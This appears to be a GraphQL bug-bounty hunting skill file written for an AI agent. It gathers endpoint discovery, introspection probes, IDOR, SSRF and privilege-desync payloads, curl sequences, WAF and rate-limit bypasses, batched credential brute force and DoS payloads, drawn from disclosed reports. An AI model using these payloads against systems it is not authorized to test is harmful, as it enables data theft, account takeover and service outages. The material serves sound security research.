---
name: graphql
description: Hunting skill for graphql vulnerabilities. Built from 12 public bug bounty reports across IDOR via node() / GID, mutation IDOR including AI/LLM features, cross-tenant IDOR, SSRF via argument, batching-DoS, query-cost-bypass, SQLi via argument, broken-object-level-authz, auth-bypass via unscoped mutations, and PII exposure from missing field-level authz. Use when hunting graphql on any target.
---

# graphql — consolidated hunting skill

> **Consolidated skill.** Collected into one place from: `hunt-graphql`, `bug-bounty §GraphQL`.
> Original `hunt-*`/`*-hunter-agent` skills moved to `~/.claude/skills/.trash/`; the `bug-bounty`/`bb-local-toolkit`/`sec-88` mega-skills were mined but left intact.

# ═══ Part 1 — Deep hunting skill (from graphql) ═══

## Crown Jewel Targets

GraphQL vulnerabilities are high-value because the attack surface is both broad and deep — a single endpoint can expose entire data models, privilege escalation paths, and cross-API state confusion. Highest payouts occur in:

- **Platform APIs** (GitHub, Shopify, Stripe-tier targets) where GraphQL mutations interact with REST APIs managing the same resources
- **Race conditions between GraphQL mutations and REST endpoints** where state synchronization is non-atomic — these hit medium-to-high severity reliably
- **Authorization persistence bugs** where team/org/repo membership state is controlled by one API but readable/writable by another
- **B2B SaaS platforms** where one tenant affecting another via schema traversal = critical
- **Internal admin GraphQL endpoints** accidentally exposed to lower-privilege users

The GitHub reports demonstrate the crown jewel pattern: **privilege that should be revoked persists because two APIs disagree on ground truth**.

---

## Attack Surface Signals

**URL Patterns:**
```
/graphql
/api/graphql
/v1/graphql
/query
/gql
/graph
/api/v2/graphql
/internal/graphql
```

**Response Headers:**
```
Content-Type: application/json  (with query body)
X-Request-Id + no REST-style path params = likely GraphQL
```

**JavaScript Source Patterns:**
```js
// grep for these in JS bundles
"query {"
"mutation {"
"__typename"
"apollo"
"ApolloClient"
"graphql-tag"
"gql`"
"operationName"
"GRAPHQL_URI"
```

**Tech Stack Signals:**
- Apollo Server/Client in JS bundles
- Relay in React apps
- `graphene` or `strawberry` (Python), `graphql-ruby`, `gqlgen` (Go), `Lighthouse` (Laravel)
- POST requests with `{"query": "..."}` body shape in Burp history
- `__schema` or `__type` in any response = confirmed GraphQL

**Recon Sources:**
- `github.com` search: `"graphql" site:target.com`
- Wayback Machine for `/graphql` paths
- JS bundle scanning with `LinkFinder` or `getallurls`

---

## Step-by-Step Hunting Methodology

1. **Discover the endpoint** — spider JS bundles, check `/graphql`, `/api/graphql`, review Burp passive scan hits for `application/json` POST with query fields

2. **Test introspection** — send the full introspection query. Even if blocked, try field-level enumeration:
   ```graphql
   { __typename }
   ```
   If that returns, introspection may be partially blocked but the schema is discoverable

3. **Map the full schema** — use `InQL` (Burp extension) or `graphql-voyager` to visualize relationships. Specifically look for:
   - Mutations that modify ownership, permissions, or membership
   - Mutations that mirror REST API functionality

4. **Identify REST/GraphQL overlap** — document every resource that can be modified via BOTH REST and GraphQL. These dual-write surfaces are your RC targets.

5. **Test authorization boundaries per mutation** — replay mutations as lower-privilege users. Does the server enforce the same authz as the equivalent REST call?

6. **Hunt cross-API state desync** — find sequences where:
   - REST action should revoke access
   - GraphQL mutation re-grants or preserves it
   - Test the ordering: REST first → GraphQL → check state; then GraphQL first → REST → check state

7. **Test for persistent privilege after role/membership changes** — remove a user via REST, then call the corresponding GraphQL mutation for that resource. Query current state via both APIs and compare.

8. **Probe for IDOR in node IDs** — GraphQL global IDs often encode object type + ID. Swap IDs across object boundaries and across account contexts.

9. **Check batch query abuse** — send arrays of operations to bypass rate limiting or amplify enumeration.

10. **Document the exact reproduction chain** — for RC bugs, time-based steps must be reproducible deterministically.

---

## Payload & Detection Patterns

**Full Introspection Query:**
```graphql
{
  __schema {
    types {
      name
      fields {
        name
        type {
          name
          kind
        }
      }
    }
  }
}
```

**Minimal Introspection Probe (bypass attempt):**
```graphql
{ __typename }
```

**curl introspection test:**
```bash
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer YOUR_TOKEN" \
  -d '{"query":"{ __schema { queryType { name } } }"}' | jq .
```

**Field suggestion probe (bypass blind introspection blocks):**
```graphql
{ unknownField }
```
If response returns `"Did you mean: [realFieldName]?"` — schema is enumerable despite introspection being disabled.

**Batch query amplification:**
```json
[
  {"query": "{ user(id: 1) { email } }"},
  {"query": "{ user(id: 2) { email } }"},
  {"query": "{ user(id: 3) { email } }"}
]
```

**RC desync test pattern (pseudo-sequence):**
```bash
# Step 1: Grant access via REST
curl -X PUT https://api.target.com/repos/ORG/REPO/teams/TEAM \
  -H "Authorization: token ADMIN_TOKEN" \
  -d '{"permission":"admin"}'

# Step 2: Revoke via REST  
curl -X DELETE https://api.target.com/repos/ORG/REPO/teams/TEAM \
  -H "Authorization: token ADMIN_TOKEN"

# Step 3: Re-assert via GraphQL mutation
curl -X POST https://api.target.com/graphql \
  -H "Authorization: bearer ATTACKER_TOKEN" \
  -d '{"query":"mutation { updateTeamsRepository(input: {repositoryId: \"REPO_ID\", teamId: \"TEAM_ID\", permission: ADMIN}) { clientMutationId } }"}'

# Step 4: Verify persistent access
curl https://api.target.com/repos/ORG/REPO/teams \
  -H "Authorization: token ADMIN_TOKEN"
```

**Grep for GraphQL in JS bundles:**
```bash
grep -Eo '(query|mutation|subscription)\s+\w+\s*[\({]' bundle.js
grep -Eo '"(/[a-z0-9/_-]*graphql[a-z0-9/_-]*)"' bundle.js
```

**InQL / clairvoyance for blind schema enumeration:**
```bash
python3 clairvoyance.py -u https://target.com/graphql \
  -H "Authorization: Bearer TOKEN" \
  -w wordlist.txt -o schema.json
```

---

## Common Root Causes

1. **Dual-write without atomic locking** — developers implement the same resource modification in both REST and GraphQL independently. Neither system is aware the other exists for that resource. State updates aren't serialized or compared.

2. **Inconsistent authorization middleware** — REST endpoints go through one auth layer (e.g., middleware chain), GraphQL resolvers go through a different resolver-level check. The same action, different enforcement.

3. **GraphQL as "new REST" migration** — teams add GraphQL mutations that mirror REST functionality without auditing the permission model. The GraphQL version is less mature and skips checks the REST version accumulated over time.

4. **Introspection left on in production** — default framework settings (Apollo, Graphene) enable introspection in all environments. Developers forget to disable it, treating it as "just documentation."

5. **Node ID trust without re-authorization** — GraphQL global IDs (`base64("ObjectType:123")`) are decoded and trusted without verifying the requesting user has access to that specific object.

6. **Mutation side effects not mirrored** — when a REST action triggers cascading effects (e.g., team removal cascades to permission revocation), the GraphQL equivalent mutation doesn't trigger the same cascades.

---

## Bypass Techniques

**Defense: Introspection disabled**
- Bypass via field suggestion errors — send invalid field names and parse "did you mean X?" responses
- Use `clairvoyance` to brute-force field names against a wordlist
- Check JS bundles for hardcoded query strings that reveal the schema

**Defense: Depth limiting**
- Fragment spread to increase effective depth without hitting the limiter:
```graphql
fragment F on User { repos { teams { members { ...F } } } }
```

**Defense: Rate limiting per IP**
- Use batch operations (array of queries in one POST)
- Distribute across authenticated sessions

**Defense: Auth checks on mutations**
- Test with tokens at different privilege tiers (viewer, member, admin)
- Test unauthenticated — some mutations don't check session at all
- Test with tokens from *different organizations* — multi-tenant IDOR

**Defense: WAF blocking `__schema`**
- Alias the introspection field:
```graphql
{ s: __schema { t: types { n: name } } }
```
- Use HTTP parameter pollution or alternate content-type headers

**Defense: Operation whitelisting (persisted queries)**
- Check if the server falls back to ad-hoc queries when the `extensions.persistedQuery` hash mismatches
- Look for a non-whitelisted endpoint (dev, staging, internal proxy)

### Alias batching: when it wins races vs when it doesn't

A common claim is "alias batching defeats per-user rate limits and double-spend protections." Whether this actually wins depends on the **resolver execution model**:

| Resolver type | Behavior on aliased mutations | Alias batching wins races? |
|---|---|---|
| Multi-threaded / `DataLoader`-batched async | Aliases run concurrently, share state via batch | **YES** — single HTTP request can amplify a race-target N times |
| Single-threaded / single-DB-connection per request | Aliases run serially; first mutation closes the door | **NO** — combine with parallel HTTP |
| Distributed gateway (Apollo Federation) | Sub-queries dispatched concurrently to subgraphs | Depends on each subgraph |

**Verification example (single-threaded Flask + SQLite resolver):**
- 10 aliased `redeemCoupon` mutations in one request → only `r1` succeeds, r2-r10 fail with `already_redeemed`. Alias batching alone is insufficient.
- The same 10 mutations as **20 parallel HTTP POSTs** → 20 successes ($2000 from a $100 coupon).

**Operator rule:** treat alias batching as a single-RTT recon primitive. For race-target exploitation, combine with `race-condition`'s parallel-HTTP / Turbo Intruder single-packet attack. Verified in `docs/verification/phase2e-jwt-graphql-race.md` Test 11 vs Test 12.

---

## Gate 0 Validation

1. **What can the attacker DO right now?**
   Must be a concrete action: access data they shouldn't see, retain privileges after revocation, modify another user's resources. "The schema is visible" alone is not enough — what does the schema unlock?

2. **What does the victim LOSE?**
   Must be a real asset: data confidentiality, access control integrity, org security guarantees. For the RC pattern: an org admin loses the guarantee that removing a team revokes all access. That's a security contract violation.

3. **Can it be reproduced in 10 minutes from scratch?**
   For RC/desync bugs: write the exact curl sequence. Run it twice. If the privilege persists deterministically (not timing-dependent flakiness), it's reportable. If it requires millisecond timing luck, document the window and test on low-load times.

---

## Real Impact Examples

**Scenario A — Covert Persistent Admin After Team Removal (GitHub-pattern)**
An attacker who legitimately had admin access to a repository via team membership gets removed by the org admin through the REST API. The attacker, before removal completes, calls the `updateTeamsRepository` GraphQL mutation to re-associate their team with admin permissions. The REST removal and GraphQL re-grant create a desync where the UI shows the team as removed, but the GraphQL state preserves admin-level access. The attacker retains covert write access to the repository indefinitely — pushing code, reading secrets in CI/CD — without appearing in the team's member list. This persists through org audits.

**Scenario B — Covert Access via Repo Transfer Race (GitHub-pattern)**
An attacker with admin access initiates a repository transfer to another organization via the REST API. During or after the transfer, they invoke `updateTeamsRepository` on the now-transferred repo's ID. Because the GraphQL mutation doesn't validate current org ownership state consistently with the REST transfer event, the original attacker's team retains admin access on a repo now owned by a different organization. The receiving org has no visibility into this team association. The attacker can exfiltrate intellectual property from an org they have no legitimate relationship with.

**Scenario C — Introspection as Reconnaissance Prerequisite (Shopify-pattern)**
On a platform where introspection is intentionally enabled (per-program rules), a hunter maps the full schema and discovers undocumented mutations for `fulfillmentOrderMove` and `inventoryAdjust` that are not surfaced in public docs. These mutations accept merchant IDs as arguments with no scoping validation visible in the schema. This recon directly enables targeted IDOR testing against merchant-to-merchant data isolation — the introspection itself is zero-severity, but it is the entry point to critical findings.

---

## Disclosed Report Citations (Backfill +9 — 2019-2024)

The following real, verified bug-bounty / coordinated-disclosure cases extend this skill beyond the original 3 internal references. Each is a distinct GraphQL subclass with a working PoC documented in the cited writeup.

4. **HackerOne — Confidential user-data exposure via GraphQL `User` type** ([H1 #489146](https://hackerone.com/reports/489146))
    - Subclass: broken field-level authorization (PII exposure)
    - Payload: direct `user(id:...)` query returning `email`, `backup_codes_hash`, `facebook_user_id`, `account_recovery_phone_number_verified_at`, `totp_enabled`
    - Root cause: backend migration introduced a GraphQL `User` type with no field-level authz; any authenticated user could enumerate PII of all users
    - Year: 2019 — **$20,000**, 1,028 upvotes

5. **HackerOne — `DestroyLlmConversation` mutation IDOR (Copilot pre-release)** ([H1 #2218334](https://hackerone.com/reports/2218334))
    - Subclass: mutation IDOR on AI/LLM feature
    - Payload: `mutation { destroyLlmConversation(input:{id:"<victim_conv_id>"}) { … } }`
    - Root cause: new LLM-conversation mutation shipped without authorization decorator; any user could destroy any conversation
    - Year: 2023 — caught pre-launch, no bounty (202 upvotes)

6. **Shopify — `BillingDocumentDownload` cross-tenant IDOR** ([H1 #2207248](https://hackerone.com/reports/2207248))
    - Subclass: IDOR on relay GID across tenants
    - Payload: `query { billingDocumentDownload(id:"gid://shopify/BillingInvoice/<other_shop_id>") { url } }`
    - Root cause: `BillingInvoice` resolver authorized the requester's shop but did not verify the invoice belonged to that shop
    - Year: 2024 — **$5,000**, 175 upvotes

7. **Shopify — Rate-limit bypass via negative cost** ([H1 #481518](https://hackerone.com/reports/481518))
    - Subclass: query-cost-calc abuse (sibling pattern to alias batching)
    - Payload: `query { products(first:-100) { … } }` — negative `first` produced a negative query-cost contribution, refilling the leaky-bucket each call
    - Root cause: query-cost calculator did not floor at zero; negative values subtracted from the consumed budget
    - Year: 2019 — **$1,000**

8. **Stripe — Cross-tenant IDOR via `UpdateAtlasApplicationPerson`** ([H1 #1066203](https://hackerone.com/reports/1066203))
    - Subclass: cross-tenant IDOR on mutation
    - Payload: `mutation { updateAtlasApplicationPerson(input:{personId:"<victim_person_id>", …}) }` — adding/modifying a co-founder on another merchant's Stripe Atlas application
    - Root cause: mutation scoped only to "is admin of some merchant," not "is admin of the merchant owning this person"
    - Year: 2020 — bounty undisclosed (resolved)

9. **EXNESS — SSRF in GraphQL `allTicks` query** ([H1 #1864188](https://hackerone.com/reports/1864188))
    - Subclass: SSRF via GraphQL argument
    - Payload: `query { allTicks(source:"http://169.254.169.254/latest/meta-data/") { … } }` — `source` arg fed into a server-side HTTP client
    - Root cause: GraphQL field accepted a URL arg and dereferenced it without scheme/host allowlist
    - Year: 2023 — **$3,000**, 249 upvotes

10. **EXNESS — GraphQL attribute-batching DoS** ([H1 #2293642](https://hackerone.com/reports/2293642))
    - Subclass: DoS via batching / deep-attribute amplification on unauth endpoint
    - Payload: single HTTP request containing N batched operations, each requesting deeply nested attribute trees, sustained until origin OOM
    - Root cause: no query-depth, query-complexity, or batch-size limits on unauthenticated `/graphql`
    - Year: 2024 — bounty undisclosed (resolved)

11. **GitLab — Malicious-runner attach via `runnerUpdate` (CVE-2023-2478)** ([Advisory](https://about.gitlab.com/releases/2023/05/05/critical-security-release-gitlab-15-11-2-released/))
    - Subclass: auth bypass on mutation / project-scope missing
    - Payload: `mutation { runnerUpdate(input:{id:"<attacker_runner_gid>", associatedProjects:["<victim_project_gid>"]}) }`
    - Root cause: `runnerUpdate` did not check that the caller had Maintainer on the target project — any user could bind their malicious runner and intercept CI jobs (build secrets, code execution)
    - Year: 2023 — Critical, CVSS 9.6 (H1 bounty undisclosed; GitLab Critical-tier typically $20k–$35k)

12. **AS Watson — Auth bypass via unrestricted `createAdminUser` mutation** ([HackerOne blog](https://www.hackerone.com/blog/how-graphql-bug-resulted-authentication-bypass))
    - Subclass: sensitive mutation reachable without authentication (introspection-aided discovery)
    - Payload: `mutation { createAdminUser(input:{email:"x@x", role:"ADMIN", password:"…"}) { token } }` invoked unauthenticated after schema enumeration via introspection
    - Root cause: schema lacked per-field authorization directives; `createAdminUser` exposed to public role
    - Year: 2023 — "Best Bug" prize at HackerOne Ambassador World Cup

---

## Related Skills & Chains

- **`idor`** — GraphQL `node(id:)` and global-relay-ID resolvers are IDOR factories: same shape, no scoping. Chain primitive: GraphQL introspection + IDOR (`node()` resolver) → cross-tenant data via base64-decoded type:id replay.
- **`api-misconfig`** — GraphQL mutations are mass-assignment magnets: clients send full input objects, server merges. Chain primitive: GraphQL mutation + extra fields (`isAdmin:true`, `verified:true`) → mass assignment → role escalation.
- **`business-logic`** — GraphQL aliases let you call the same mutation N times in one request, defeating per-request rate limits. Chain primitive: aliased mutation + business-logic flaw → coupon redeemed N times in single network round-trip.
- **`race-condition`** — GraphQL batching collapses N mutations into one HTTP packet — perfect single-packet race vehicle. Chain primitive: GraphQL batch + race → atomic-update missing → double-spend balance.
- **`security-arsenal`** — Load the GraphQL Payload Pack: introspection query, schema-suggestion error probe, alias amplification template, depth-bomb DoS payload, batch-attack template.
- **`triage-validation`** — Apply the Body-Diff Rule: introspection alone is informational; require a concrete cross-tenant read or mutation-with-impact PoC before submitting.

---

# ═══ Part 2 — Field notes (from bug-bounty) ═══

## GraphQL

### Introspection (alone = Informational, but reveals attack surface)
```graphql
{ __schema { types { name fields { name type { name } } } } }
```

### Missing Field-Level Auth
```graphql
# User query returns only own data
{ user(id: 1) { name email } }
# But node() bypasses per-object auth:
{ node(id: "dXNlcjoy") { ... on User { email phoneNumber ssn } } }
```

### Batching Attack (Rate Limit Bypass)
```json
[
  {"query": "{ login(email: \"user@test.com\", password: \"pass1\") }"},
  {"query": "{ login(email: \"user@test.com\", password: \"pass2\") }"},
  "...100 more..."
]
```

---

## Related sec-88 references (left in place, not dismantled)

- `~/.claude/skills/sec-88/references/api-sec.md`


# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `graphql.md`

## Cross-references (full text lives in the sibling skill)

- `application-layer-dos.md` — primary home: `dos` skill
- `web-api-pentesting.md` — primary home: `api-misconfig` skill

## Cards

<!-- card:graphql.md -->
### ▸ GraphQL Security Testing
*source: `methodology/cards/vuln/graphql.md`*

# GraphQL Security Testing

`pentesting-web/graphql.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/graphql.md)

> GraphQL endpoints frequently ship without authorization in resolvers, with introspection, batching, aliases and federation internals exposed, enabling IDOR/BOLA, auth bypass, data dumping, brute-force amplification, CSRF and DoS.

## Fire when you see (fingerprints)
- Endpoint paths: /graphql, /graphiql, /graphql.php, /graphql/console, /api/graphql, /graphql/api, /graphql/graphql, /api
- Universal query `query{__typename}` returns `{"data":{"__typename":"Query"}}`
- POST requests with Content-Type: application/json containing operationName/variables/query keys
- Error envelopes with `errors` array and messages like `Field 'x' not found on type 'Y'` or `Did you mean 'openPR'?`
- Engine fingerprints: Apollo `Directive "@deprecated" may not be used on QUERY.`; GraphQL Ruby `'@deprecated' can't be applied to queries`
- Apollo Federation subgraph markers: root fields `_service { sdl }` and `_entities(representations:...)`, types with `@key(fields:...)`
- Relay-style root field `node(id: ID!)` and opaque global IDs like `/books/1`
- extensions.persistedQuery with sha256Hash (APQ); PersistedQueryNotFound error
- scalar Upload / multipart/form-data mutations (uploadAvatar, createMediaItem, import*)
- graphql-ws WebSocket subprotocol on wss://.../graphql


## Detection
- Send `query{__typename}` to confirm endpoint
- Introspection: `query={__schema{types{name,fields{name}}}}` and full IntrospectionQuery (delete onOperation/onFragment/onField directives if it fails)
- Trigger errors: `?query={__schema}`, `?query={}`, `?query={thisdefinitelydoesnotexist}` to harvest schema hints
- graphw00f to fingerprint engine; InQL v6.1+ engine fingerprinter + error-based schema bruteforcer (type-mismatch probes leak real types like [Episode!])
- clairvoyance / GraphQuail to reconstruct schema when introspection disabled (from error suggestions / observed traffic)
- Search JS source in DevTools: `file:* mutation`, `file:* query` for preloaded operations
- Check version against known CVEs after fingerprinting engine


## Exploitation
- Broken authorization: endpoints check authN but not authZ; modify query variables (e.g. uid brute force `query={user(uid:1){user,password}}`) to read other users' data
- Empty-string search dump: `query={theusers(description:""){username,password}}` dumps all rows
- Mutation IDOR -> account takeover by changing other account's username/data via updateProfile
- Auth bypass by chaining queries: append a second operation (e.g. register) after forgotPassword in one document
- Relay node(id:) alternate resolver bypass: direct `book(id:)` denied but `node(id:){... on Book{...}}` returns protected object
- Apollo Federation: query subgraph directly to skip router enforcement - `_service{sdl}` dumps full SDL (works even when introspection disabled), `_entities(representations:[{__typename:"User",id:"1"}]){... on User{id email}}` fetches arbitrary entities mimicking the router
- Multipart Upload abuse: variable reuse (same $f in two args) for double-read/memory pressure; orphan/excess file parts for disk/RAM exhaustion


## Escalation
- CSRF: GraphQL over POST often also accepts form-urlencoded (no preflight); GET sometimes executes queries/mutations without CSRF token; multipart upload is a simple request so cross-origin without preflight
- Cross-site WebSocket hijacking (CSWSH) against cookie-auth GraphQL
- XS-Search to exfiltrate content using victim credentials
- SQLi/NoSQLi/SSRF through resolver arguments once schema mapped (InQL auto-variable-generation feeds Repeater/Intruder)
- WPGraphQL createMediaItem filePath SSRF->RCE (CVE-2023-23684): write PHP for code execution
- Subgraph extensions tracing leaks service names, implementation details, timings


## Bypasses
- Introspection filter bypass: insert space/newline/comma after `__schema` keyword to defeat regex blocks
- Switch method: GET or POST x-www-form-urlencoded if restrictions apply only to JSON POST
- WebSocket (graphql-ws) to bypass WAF and leak schema
- APQ is NOT a safelist: send hash, on PersistedQueryNotFound resend with full `query` string - server executes and caches it; hash-only GET path may dodge WAF rules
- Rate-limit bypass via aliases: many aliased operations (isValidDiscount brute force) or batching credential pairs in one HTTP request to evade external rate monitors
- Incremental delivery @defer/@stream splits response into chunks to bypass body-size WAF rules that only inspect first chunk


## Payloads
```
Introspection: `query={__schema{types{name,fields{name,args{name,description,type{name,kind,ofType{name,kind}}}}}}}`
Auth bypass chain appending `register` after `forgotPassword` in one operation
node() BOLA: `query ViaNode { node(id:"/books/1"){ id ... on Book { title } } }`
Federation SDL: `{"query":"query{_service{sdl}}"}`; entities: `_entities(representations:[{__typename:"User",id:"1"}]){... on User{id email}}`
APQ probe: extensions.persistedQuery{version:1,sha256Hash:...} then retry with full query on PersistedQueryNotFound
Alias brute force: isValidDiscount with isValidDiscount2/3 aliases in one request
Batching auth brute: JSON array of login mutations with different creds
Alias overloading DoS: 100x `aliasN:__typename`
Array batching DoS: `[{query:...},{query:...},...]`
Directive overloading DoS: `{__typename @include(if:true) @include(if:true)...}`
@defer amplification generating ~2000 deferred fields
Upload variable reuse curl: operations with a/b:uploadAvatar(file:$f), map {"0":["variables.f"]}
GET mutation test: `curl -G .../graphql --data-urlencode 'query=mutation{updateTestRecord(id:"1",value:"probe"){id}}'`
```


## Tools
- graphw00f (engine fingerprint)
- graphql-cop (misconfig checks incl GET-mutation, alias/batch/directive overloading)
- batchql
- GraphCrawler
- InQL / GQLSpection (Burp ext + CLI, auto query gen, schema bruteforce, engine fingerprint)
- clairvoyance (schema recovery without introspection)
- GraphQuail (Burp ext builds schema from traffic)
- GraphQLmap (CLI injection automation)
- graphql-path-enum
- GraphQL Voyager / graphiql / Altair (GUI clients)
- graphql-threat-matrix
- graphql-wordlist (Escape-Technologies)
- graphql-armor (defensive middleware)


## Notes
- GraphQL provides no authN/authZ itself - must be enforced in resolvers
- GraphQL-over-HTTP: servers MUST support POST, MAY support GET, and MUST reject mutations over GET (test this)
- Cookies without SameSite are treated as Lax - only sent on top-level GET navigations, so prove browser CSRF with target's real cookie/CSRF behavior, not just a CLI request
- For GET-mutation/CSRF proof, verify a fresh side effect and restore test-record state; HTTP 200 / error-free envelope alone is not proof
- InQL auto-variable defaults: String->exampleString, Int->42, Float->3.14, Boolean->true, ID->123, ENUM->first value
- Recent CVEs: CVE-2024-47614 async-graphql directive DoS (<7.0.10); CVE-2024-40094 graphql-java ENF depth bypass; CVE-2023-23684 WPGraphQL SSRF->RCE; CVE-2025-32031 Apollo Gateway fragment fan-out DoS (<2.10.1)
- _service field not in composed supergraph, so a public endpoint answering _service{sdl} is a directly-reached subgraph, not the router


## Diagrams to review (not in text)
- `../images/Screenshot from 2021-03-13 18-17-48.png` — Screenshot: introspection view where queryType 'Query' exposes a queryable field 'flags' (an object type). Look at which root fields are directly queryable.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/Screenshot from 2021-03-13 18-17-48.png
- `../images/Screenshot from 2021-03-13 18-22-57 (1).png` — Screenshot: definition of the Flags object showing it contains 'name' and 'value' fields. Look for the object's field list.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/Screenshot from 2021-03-13 18-22-57 (1).png
- `../images/image (958).png` — Screenshot: example where the object to query is a primitive type (string), queried directly as query={hiddenFlags}. Look at the primitive-type field shape.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (958).png
- `../images/image (880).png` — Screenshot: example extracting saved usernames and passwords from user/users objects that need no argument. Look at which fields were pulled.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (880).png
- `../images/image (1042).png` — Screenshot: error returned when querying user/users without the required argument. Shows the error that reveals an argument is needed.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1042).png
- `../images/image (90).png` — Screenshot: successful IDOR result of query={user(uid:1){user,password}} returning a username and password via uid brute force. Look at the returned credential data.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (90).png
- `../images/image (707).png` — Screenshot: error from query={user(uid:1){noExists}} revealing valid field names by rejection. Look at the field-suggestion error text.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (707).png
- `../images/Screenshot from 2021-03-13 18-26-27 (1).png` — Screenshot: introspection showing MutationType 'Mutation' containing mutation names like addPerson. Look for the declared mutations list.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/Screenshot from 2021-03-13 18-26-27 (1).png
- `../images/image (1081).png` — Screenshot: batching brute-force request with 3 email/password pairs in one HTTP request. Look at how multiple credential pairs are packed via aliases/batch.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1081).png
- `../images/image (119) (1).png` — Screenshot: batching brute-force response where 1st and 3rd returned null/error but 2nd returned a valid auth session token. Look at which batched entry succeeded and the token.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (119) (1).png
- `../images/GraphQLAuthBypassMethod.PNG` — Screenshot: auth bypass by appending a 'register' query after a 'forgotPassword' operation, with a user variable, to register a new user. Look at the combined operation structure.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/GraphQLAuthBypassMethod.PNG


## Related
- pentesting-web/idor.md (BOLA/object-level authz)
- pentesting-web/csrf-cross-site-request-forgery.md
- pentesting-web/websocket-attacks.md (CSWSH)
- pentesting-web/xs-search/index.html
- pentesting-web/application-layer-dos.md



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Field Duplication DoS: raw lists this as a DISTINCT primitive (same field, e.g. __typename, repeated hundreds of times WITHOUT aliases, forcing redundant resolution). Card lists Alias Overloading, Array Batching, Directive Overloading and @defer, but omits Field Duplication entirely. Card should add it as a fourth non-alias DoS payload (graphql-cop check).

---

